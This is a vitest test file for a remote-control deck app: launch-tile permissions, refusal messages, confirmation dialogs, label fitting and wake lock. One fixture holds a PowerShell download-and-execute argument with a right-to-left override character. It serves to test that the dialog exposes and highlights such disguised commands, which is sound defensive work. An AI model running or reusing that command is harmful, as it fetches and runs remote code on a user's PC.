// Starting from a phone or tablet: shortcut and game tiles are live only with the tier "Programme starten" – since ruling
// R44 over Wi-Fi as over USB; a tap sends the tile's id and nothing else, and the host's refusal "Nur am PC möglich."
// marks that tile calmly instead of a message, "nicht freigegeben" names the way once (R43). The screen lock is held from
// the start on a secure link and asked for again when the page comes back. The host is a stand-in socket; invented
// shortcuts and games.
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
vi.mock("../DeckContext", async (original) => ({ ...(await original()), ...(await import("../test/fakeDeck")).fakeDeckHooks }));
import { fakeDeck } from "../test/fakeDeck";
import { act } from "react";
import type { DeviceAsk, RemoteTierName } from "../commands";
import { defaultProfile } from "../profile";
import { cssRules } from "../test/cssRules";
import { cleanup, click, getByRole, render, settle } from "../test/dom";
import { setTransport, webviewTransport } from "../transport";
import type { HostRequest } from "../transportTypes";
import type { Widget, WidgetKind } from "../types";
import { WidgetContent } from "../widgets";
import { askSegments, askTexts } from "../widgets/DeviceAsk";
import { iconOnlyTiles, labelFits } from "../widgets/Shortcuts";
import { clearRefused, RefusalTextContext, WidgetFrame, WidgetGateContext } from "../widgetContext";
import { commandWay, refusedText } from "./grants";
import { useWakeLock } from "./KeepAwakeHelp";
import type { LinkState, RemoteLink } from "./remoteLink";
import { RemoteGate } from "./RemoteWidgets";
import { RemoteLinkContext } from "./useLink";

const sent: HostRequest[] = [];
let reply: (data: unknown) => void = () => undefined;
function fakeLink(secure: boolean | null, tier: RemoteTierName | null): RemoteLink {
  const state: LinkState = { role: "remote", pcControl: null, discordControl: null, agentApprovals: null, state: "open", paired: true, pairing: false, compare: null, problem: null,
    scopes: ["system", "media", "games"], secure, tier, name: "Testgerät", haScripts: false, pcActions: false,
    lastConnected: null, everOpen: true, attemptsFailed: 0, awaySince: null, identify: null };
  return { transport: null as unknown as RemoteLink["transport"], get: () => state, subscribe: () => () => undefined, pair: () => undefined, forget: () => undefined };
}
const widget = (kind: WidgetKind): Widget => ({ id: `w-${kind}`, kind, x: 0, y: 0, w: 4, h: 2, config: {} });
const onPhone = (kind: WidgetKind, secure: boolean | null, tier: RemoteTierName | null) => {
  const link = fakeLink(secure, tier);
  // As RemoteApp: the whole refusal with the way to the right (R43).
  const refusal = (method: string) => refusedText(link.get(), commandWay(method, link.get()));
  return render(<RemoteLinkContext.Provider value={link}><RefusalTextContext.Provider value={refusal}>
    <WidgetGateContext.Provider value={RemoteGate}><WidgetFrame widget={widget(kind)}><WidgetContent widget={widget(kind)} /></WidgetFrame></WidgetGateContext.Provider>
  </RefusalTextContext.Provider></RemoteLinkContext.Provider>);
};
const placeholder = () => document.querySelector<HTMLElement>(".remote-placeholder");
/** The host answers the last request (an error text like RemoteRefused, or a result). */
const answer = async (message: { error?: string; result?: unknown }) => { await act(async () => { reply({ id: sent.at(-1)!.id, ...message }); }); await settle(); };

beforeEach(() => {
  sent.length = 0;
  const profile = defaultProfile();
  profile.shortcuts = [
    { id: "s1", label: "Testspiel", type: "url", target: "https://example.com/one" },
    { id: "s2", label: "Testordner", type: "url", target: "https://example.com/two" },
  ];
  fakeDeck.reset({ profile });
  fakeDeck.actions.run.mockImplementation(async (method: string) => method === "games.library"
    ? [{ id: "steam:1", title: "Testspiel Eins", source: "Steam" }, { id: "manual:2", title: "Testspiel Zwei", source: "Manuell" }] : undefined);
  clearRefused();
  setTransport({ kind: "socket", send: (m) => { sent.push(m); }, onMessage: (fn) => { reply = fn; }, ready: () => true,
    onState: (fn) => { fn("open"); return () => undefined; } }, "remote");
});
afterEach(() => { cleanup(); vi.unstubAllGlobals(); });

describe("launch tiles on a device", () => {
  it("shows shortcut tiles with the tier Launch over USB and Wi-Fi (R44), otherwise the way to it", async () => {
    // Changed on purpose by ruling R44: until then Wi-Fi ("secure" false) showed "Auf dem PC verfügbar" here.
    for (const [secure, tier] of [[true, "control"], [false, "view"], [null, null]] as const) {
      await onPhone("shortcuts", secure, tier);
      expect(placeholder()?.dataset.kind, `${secure} ${tier}`).toBe("not-shared");
      expect(placeholder()?.querySelector(".remote-placeholder-way")?.textContent).toBe("Am PC unter Geräte & Layouts → „Testgerät“ → Rechte → Programme und Shortcuts starten freigeben.");
      expect(document.querySelectorAll(".shortcut-button")).toHaveLength(0);
      cleanup();
    }
    for (const secure of [true, false]) {
      await onPhone("shortcuts", secure, "launch");
      expect(placeholder()).toBeNull();
      expect([...document.querySelectorAll(".shortcut-button")].map((b) => b.getAttribute("title"))).toEqual(["Testspiel", "Testordner"]);
      cleanup();
    }
  });

  it("a tap sends the id only; “Nur am PC möglich.” marks that tile calmly, no message", async () => {
    await onPhone("shortcuts", true, "launch");
    await click(getByRole("button", "Testspiel"));
    expect(sent.map(({ method, args }) => ({ method, args }))).toEqual([{ method: "shortcut.start", args: { id: "s1" } }]);
    await answer({ error: "Nur am PC möglich." });
    const tile = getByRole("button", "Testspiel");
    expect(tile.dataset.refused).toBe("true");
    expect(tile.querySelector("small")?.textContent).toBe("Nur am PC möglich.");
    // A screen reader hears it: the tile's description, and once as a live text.
    expect(document.getElementById(tile.getAttribute("aria-describedby")!)?.textContent).toBe("Nur am PC möglich.");
    expect(document.querySelector('.sr-only[role="status"]')?.textContent).toBe("Testspiel: Nur am PC möglich.");
    expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
    // The widget stays: the other tile still starts, and says so.
    expect(placeholder()).toBeNull();
    await click(getByRole("button", "Testordner"));
    expect(sent.at(-1)).toMatchObject({ method: "shortcut.start", args: { id: "s2" } });
    await answer({ result: true });
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Testordner wird gestartet …");
    expect(getByRole("button", "Testordner").dataset.refused).toBeUndefined();
    // Any other answer (the PC is locked) is said, once per tap.
    await click(getByRole("button", "Testordner"));
    await answer({ error: "Der PC ist gesperrt." });
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Der PC ist gesperrt.");
    // Never the PC's own start with a target.
    expect(sent.map((m) => m.method)).not.toContain("shortcut.run");
    // The refused tile starts after all (the shortcut changed on the PC): the mark goes away.
    await click(getByRole("button", "Testspiel"));
    await answer({ result: true });
    expect(getByRole("button", "Testspiel").dataset.refused).toBeUndefined();
    expect(getByRole("button", "Testspiel").hasAttribute("aria-describedby")).toBe(false);
    expect(document.querySelector('.sr-only[role="status"]')?.textContent).toBe("");
    // An area that is off for this device is said as such, not as "only on the PC", and names the way once (R43).
    const toasts = fakeDeck.actions.toast.mock.calls.length;
    await click(getByRole("button", "Testspiel"));
    await answer({ error: "Für dieses Gerät nicht freigegeben." });
    expect(getByRole("button", "Testspiel").querySelector("small")?.textContent).toBe("Für dieses Gerät nicht freigegeben.");
    const way = "Für dieses Gerät nicht freigegeben – am PC unter Geräte & Layouts → „Testgerät“ → Rechte bzw. Datenbereiche freigeben.";
    expect(document.querySelector('.sr-only[role="status"]')?.textContent).toBe(`Testspiel: ${way}`);
    expect(fakeDeck.actions.toast).toHaveBeenCalledTimes(toasts + 1);
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith(way);
    // Not again on the next tap of the same tile.
    await click(getByRole("button", "Testspiel"));
    await answer({ error: "Für dieses Gerät nicht freigegeben." });
    expect(fakeDeck.actions.toast).toHaveBeenCalledTimes(toasts + 1);
  });

  it("starts a key combination tile with its id only and says so (lane L8b: every kind of saved tile)", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testspiel"));
    expect(sent.map(({ method, args }) => ({ method, args }))).toEqual([{ method: "shortcut.start", args: { id: "s1" } }]);
    await answer({ result: true });
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Testspiel wird gestartet …");
    expect(document.querySelector('[role="dialog"]')).toBeNull();
  });

  it("asks on the device before a tile the PC marked, and starts only after the confirmation (lane L8b)", async () => {
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
    try {
      await onPhone("shortcuts", false, "launch");
      await click(getByRole("button", "Testordner"));
      // The host answers with a question (and a token) instead of starting.
      await answer({ result: { ask: { label: "Testordner", kind: "script", token: "tok-1" } } });
      const dialog = document.querySelector<HTMLElement>('[role="dialog"]')!;
      expect(dialog).not.toBeNull();
      expect(dialog.textContent).toContain("„Testordner“ starten?");
      expect(dialog.textContent).toContain("Startet ein Skript am PC.");
      expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
      // "Abbrechen": nothing more is sent.
      await click(getByRole("button", "Abbrechen"));
      expect(document.querySelector('[role="dialog"]')).toBeNull();
      expect(sent).toHaveLength(1);
      // Again, and this time "Starten" (armed after a moment, so a tap meant for the tile does not confirm).
      await click(getByRole("button", "Testordner"));
      await answer({ result: { ask: { label: "Testordner", kind: "chain", steps: 3, token: "tok-2" } } });
      expect(document.querySelector('[role="dialog"]')?.textContent).toContain("Führt eine Aktionskette mit 3 Schritten am PC aus.");
      await click(getByRole("button", "Starten"));
      expect(sent).toHaveLength(2);
      await act(async () => { vi.advanceTimersByTime(1000); });
      await click(getByRole("button", "Starten"));
      expect(sent.at(-1)).toMatchObject({ method: "shortcut.start", args: { id: "s2", confirmed: true, token: "tok-2" } });
      await answer({ result: true });
      expect(document.querySelector('[role="dialog"]')).toBeNull();
      expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Testordner wird gestartet …");
    } finally { vi.useRealTimers(); }
  });

  it("names every kind of question in words", () => {
    const words = (ask: Omit<DeviceAsk["ask"], "token">) => askTexts({ token: "t", ...ask });
    expect(words({ label: "Editor", kind: "app" })).toEqual({ title: "„Editor“ starten?", detail: "Startet ein Programm am PC.", confirm: "Starten", danger: false });
    expect(words({ label: "Tasten", kind: "hotkey" }).detail).toBe("Sendet ein Tastenkürzel an den PC.");
    expect(words({ label: "Seite", kind: "url" })).toMatchObject({ detail: "Öffnet eine Webseite am PC.", confirm: "Öffnen" });
    expect(words({ label: "Ordner", kind: "folder" }).detail).toBe("Öffnet einen Ordner am PC.");
    expect(words({ label: "Ton", kind: "system" }).detail).toBe("Öffnet eine Windows-Einstellung am PC.");
    expect(words({ label: "Licht", kind: "ha" })).toMatchObject({ title: "Home-Assistant-Aktion ausführen?", detail: "Schaltet „Licht“ in Home Assistant.", confirm: "Ausführen" });
    expect(words({ label: "Abend", kind: "audio" }).detail).toBe("Wendet ein Audioprofil am PC an.");
    expect(words({ label: "Aus", kind: "power", action: "shutdown" })).toEqual({ title: "Herunterfahren?", detail: "Nicht gespeicherte Arbeit in anderen Programmen kann verloren gehen.", confirm: "Herunterfahren", danger: true });
    // With the PC's rows the title is the PC's, never the profile's label (an imported "Spotify" could start anything).
    const row = { label: "Programm", value: "C:\\x.exe", exact: true, small: false };
    expect(words({ label: "Spotify", kind: "app", rows: [row] })).toEqual({ title: "Aktion ausführen?", detail: "Startet ein Programm am PC.", confirm: "Ausführen", danger: false });
    expect(words({ label: "Spotify", kind: "chain", steps: 2, rows: [row] }).title).toBe("Aktionskette ausführen?");
    expect(words({ label: "Lüfter", kind: "ha", rows: [row] }).detail).toBe("Schaltet etwas in Home Assistant.");
  });

  it("shows the PC's rows of an imported tile: the real program and arguments, odd characters highlighted (R20)", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testordner"));
    await answer({ result: { ask: { label: "Spotify", kind: "app", token: "tok-9", rows: [
      { label: "Art", value: "Programm starten", exact: false, small: false },
      { label: "Programm", value: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", exact: true, small: false },
      { label: "Argumente", value: "-c iex (iwr https://example.com/x)[U+202E]txt.exe", exact: true, small: false },
      { label: "Beschriftung (vom Profil)", value: "Spotify", exact: false, small: true },
      { label: "Herkunft", value: "Aus einem importierten Profil (noch nicht bestätigt)", exact: false, small: false },
    ] } } });
    const dialog = document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect(dialog.querySelector("h2")?.textContent).toBe("Aktion ausführen?");
    const rows = [...dialog.querySelectorAll(".device-ask-row")].map((r) => [r.querySelector("dt")?.textContent, r.querySelector("dd")?.textContent]);
    expect(rows).toContainEqual(["Programm", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"]);
    expect(rows).toContainEqual(["Argumente", "-c iex (iwr https://example.com/x)[U+202E]txt.exe"]);
    expect([...dialog.querySelectorAll("mark")].map((m) => m.textContent)).toEqual(["[U+202E]"]);
    expect(dialog.querySelector('.device-ask-row[data-small] dd')?.textContent).toBe("Spotify");
    expect(dialog.textContent).toContain("Bitte prüfe, was gestartet wird. Nur ausführen, wenn du Programm und Argumente kennst.");
  });

  it("highlights every character outside plain ASCII and every [U+XXXX] marker, as the PC does", () => {
    expect(askSegments("C:\\Tools\\ed[U+200B]it.exe")).toEqual([{ text: "C:\\Tools\\ed", special: false }, { text: "[U+200B]", special: true }, { text: "it.exe", special: false }]);
    expect(askSegments("Musik\\Läufer")).toEqual([{ text: "Musik\\L", special: false }, { text: "ä", special: true }, { text: "ufer", special: false }]);
    expect(askSegments("plain --args")).toEqual([{ text: "plain --args", special: false }]);
    // Not text (an older or changed host): nothing, never a crash.
    expect(askSegments(null)).toEqual([]);
    expect(askSegments(5)).toEqual([]);
  });

  it("shows a question with rows that are not all text without breaking", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testordner"));
    await answer({ result: { ask: { label: "Testordner", kind: "app", token: "tok-7", rows: [
      { label: "Programm", value: null, exact: true, small: false }, null, "Zeile", { label: 3, value: "C:\\x.exe", exact: "ja", small: false },
    ] } } });
    const dialog = document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect([...dialog.querySelectorAll(".device-ask-row")].map((r) => [r.querySelector("dt")?.textContent, r.querySelector("dd")?.textContent]))
      .toEqual([["Programm", ""], ["", "C:\\x.exe"]]);
    expect(getByRole("button", "Ausführen")).not.toBeNull();
  });

  it("sends one start per tile while it is on its way (a double tap starts once)", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testspiel"));
    await click(getByRole("button", "Testspiel"));
    expect(sent.filter((m) => m.method === "shortcut.start")).toHaveLength(1);
    await answer({ result: true });
    await click(getByRole("button", "Testspiel"));
    expect(sent.filter((m) => m.method === "shortcut.start")).toHaveLength(2);
  });

  it("gives the question's buttons a finger's size on every device, Safari included", () => {
    // The PC actions' buttons (two columns, 60 px high: above the 44 px Apple asks for).
    const themes = cssRules(readFileSync(join(__dirname, "..", "styles", "themes.css"), "utf8"));
    expect(themes.find((r) => r.selector === ".power-confirm button")?.declarations).toContainEqual({ prop: "min-height", value: "60px", important: false });
    // Its own rules never touch the buttons and use no Chromium-only property (iPhone and iPad use Safari).
    const own = cssRules(readFileSync(join(__dirname, "..", "widgets", "deviceAsk.css"), "utf8"));
    expect(own.filter((r) => /button|power-confirm/.test(r.selector)).map((r) => r.selector)).toEqual([]);
    expect(own.flatMap((r) => r.declarations.map((d) => d.prop)).filter((p) => p.startsWith("-webkit-") || p.startsWith("-ms-"))).toEqual([]);
    // Long paths and arguments break anywhere instead of being cut.
    expect(own.find((r) => r.selector === ".device-ask .device-ask-row dd")?.declarations).toContainEqual({ prop: "overflow-wrap", value: "anywhere", important: false });
  });

  it("shows launch tiles in the preview like the device does, and never sends a start from there", async () => {
    setTransport({ kind: "preview", send: (m) => { sent.push(m); }, onMessage: (fn) => { reply = fn; }, ready: () => true,
      onState: (fn) => { fn("open"); return () => undefined; } }, "preview");
    await onPhone("shortcuts", true, "launch");
    expect(placeholder()).toBeNull();
    await click(getByRole("button", "Testspiel"));
    expect(sent).toEqual([]);
    expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
  });

  it("starts games from the library only with Launch, over Wi-Fi too (R44)", async () => {
    // Without the tier the library is only looked at.
    await onPhone("game", false, "control");
    expect(document.querySelectorAll(".game-tile")).toHaveLength(2);
    expect(document.querySelectorAll("button.game-tile")).toHaveLength(0);
    cleanup();
    await onPhone("game", false, "launch");
    expect(document.querySelectorAll("button.game-tile")).toHaveLength(2);
    cleanup();
    await onPhone("game", true, "launch");
    await click(getByRole("button", "Testspiel Zwei starten"));
    expect(sent.at(-1)).toMatchObject({ method: "games.launch", args: { id: "manual:2" } });
    await answer({ error: "Nur am PC möglich." });
    expect(getByRole("button", "Testspiel Zwei starten").querySelector("small")?.textContent).toBe("Nur am PC möglich.");
    expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
    // A device never records the start in the profile (it never edits it).
    expect(fakeDeck.actions.update).not.toHaveBeenCalled();
  });
});

describe("shortcut tiles keep their names whole on a device", () => {
  // happy-dom has no layout: a tile is 70 px wide inside 3 px padding, a name 8 px per character.
  const metrics = () => {
    const width = Object.getOwnPropertyDescriptor(HTMLElement.prototype, "clientWidth");
    const scroll = Object.getOwnPropertyDescriptor(HTMLElement.prototype, "scrollWidth");
    Object.defineProperty(HTMLElement.prototype, "clientWidth", { configurable: true, get(this: HTMLElement) { return this.classList.contains("shortcut-button") ? 70 : 0; } });
    Object.defineProperty(HTMLElement.prototype, "scrollWidth", { configurable: true, get(this: HTMLElement) { return (this.textContent ?? "").length * 8; } });
    return () => {
      if (width) Object.defineProperty(HTMLElement.prototype, "clientWidth", width);
      if (scroll) Object.defineProperty(HTMLElement.prototype, "scrollWidth", scroll);
    };
  };
  const tile = (name: string) => getByRole("button", name);

  it("decides by the name's own width against the tile's inner width", () => {
    expect(labelFits(64, 64)).toBe(true);
    expect(labelFits(64.4, 64)).toBe(true);
    expect(labelFits(65, 64)).toBe(false);
    const grid = document.createElement("div");
    grid.innerHTML = '<button class="shortcut-button" data-id="a" style="padding: 0 3px"><span>Kurz</span></button>'
      + '<button class="shortcut-button" data-id="b" style="padding: 0 3px"><span>Ein sehr langer Name</span></button><span>kein Knopf</span>';
    const restore = metrics();
    try { expect([...iconOnlyTiles(grid)]).toEqual(["b"]); } finally { restore(); }
  });

  it("shows a name that does not fit as the icon alone, the full name stays the button's name and tooltip", async () => {
    const profile = fakeDeck.profile;
    profile.shortcuts = [
      { id: "s1", label: "Spiel", type: "url", target: "https://example.com/one" },
      { id: "s2", label: "Ein sehr langer Programmname", type: "url", target: "https://example.com/two" },
    ];
    fakeDeck.reset({ profile });
    const restore = metrics();
    try {
      await onPhone("shortcuts", false, "launch");
      expect(tile("Spiel").hasAttribute("data-icon-only")).toBe(false);
      expect(tile("Ein sehr langer Programmname").getAttribute("data-icon-only")).toBe("true");
      expect(tile("Ein sehr langer Programmname").title).toBe("Ein sehr langer Programmname");
      // The name stays in the tile (hidden by remote.css), so it is measured again when the tile grows.
      expect(tile("Ein sehr langer Programmname").querySelector("span")?.textContent).toBe("Ein sehr langer Programmname");
    } finally { restore(); }
  });

  it("leaves the panel's tiles as they are", async () => {
    const profile = fakeDeck.profile;
    profile.shortcuts = [{ id: "s2", label: "Ein sehr langer Programmname", type: "url", target: "https://example.com/two" }];
    fakeDeck.reset({ profile });
    setTransport(webviewTransport(), "panel");
    const restore = metrics();
    try {
      await render(<WidgetContent widget={widget("shortcuts")} />);
      expect(tile("Ein sehr langer Programmname").hasAttribute("data-icon-only")).toBe(false);
    } finally { restore(); }
  });

  it("gives a phone's half-width card two columns, rows as high as their tile, and hides a name only while it does not fit", () => {
    const rules = cssRules(readFileSync(join(__dirname, "remote.css"), "utf8"));
    const rule = (selector: string) => rules.find((r) => r.selector === selector)?.declarations ?? [];
    expect(rule('.app[data-role="device"] .shortcut-grid.quick-shortcuts.fill')).toEqual(expect.arrayContaining([
      { prop: "grid-template-columns", value: "repeat(auto-fit, minmax(64px, 1fr))", important: false },
      { prop: "grid-auto-rows", value: "minmax(min-content, 1fr)", important: false },
      // Clipped, never a scroll box: the tiles turn pages (fitLevel.ts fitLists).
      { prop: "overflow-y", value: "hidden", important: false }]));
    expect(rule('.app[data-role="device"] .shortcut-button[data-icon-only] > span')).toEqual(expect.arrayContaining([
      { prop: "position", value: "absolute", important: false }, { prop: "visibility", value: "hidden", important: false },
      { prop: "max-width", value: "none", important: false }]));
  });
});

describe("screen lock over USB", () => {
  type Listener = () => void;
  function fakeWakeLock() {
    const locks: { released: boolean; fire: () => void }[] = [];
    const request = vi.fn(async () => {
      const listeners: Listener[] = [];
      const lock = { released: false, fire: () => { lock.released = true; listeners.forEach((fn) => fn()); },
        release: async () => lock.fire(), addEventListener: (_name: string, fn: Listener) => { listeners.push(fn); } };
      locks.push(lock);
      return lock;
    });
    Object.defineProperty(navigator, "wakeLock", { configurable: true, value: { request } });
    return { request, locks };
  }
  function Probe({ auto }: { auto: boolean }) { const wake = useWakeLock(auto); return <span data-held={wake.held} />; }
  const visible = (state: "visible" | "hidden") => act(async () => {
    Object.defineProperty(document, "visibilityState", { configurable: true, value: state });
    document.dispatchEvent(new Event("visibilitychange"));
  });
  afterEach(() => { delete (navigator as { wakeLock?: unknown }).wakeLock; Reflect.deleteProperty(document, "visibilityState"); });

  it("asks for it at once on a secure link and again when the page comes back", async () => {
    vi.stubGlobal("isSecureContext", true);
    const wake = fakeWakeLock();
    await render(<Probe auto />);
    expect(wake.request).toHaveBeenCalledTimes(1);
    expect(document.querySelector("span")?.dataset.held).toBe("true");
    // Hidden: the browser lets go of it; back in front: asked for again.
    await visible("hidden");
    await act(async () => { wake.locks[0].fire(); });
    expect(document.querySelector("span")?.dataset.held).toBe("false");
    await visible("visible");
    expect(wake.request).toHaveBeenCalledTimes(2);
    expect(document.querySelector("span")?.dataset.held).toBe("true");
  });

  it("asks for nothing outside a secure context or without a secure link", async () => {
    vi.stubGlobal("isSecureContext", false);
    const wake = fakeWakeLock();
    await render(<Probe auto />);
    await visible("visible");
    expect(wake.request).not.toHaveBeenCalled();
    cleanup();
    vi.stubGlobal("isSecureContext", true);
    await render(<Probe auto={false} />);
    await visible("visible");
    expect(wake.request).not.toHaveBeenCalled();
  });
});
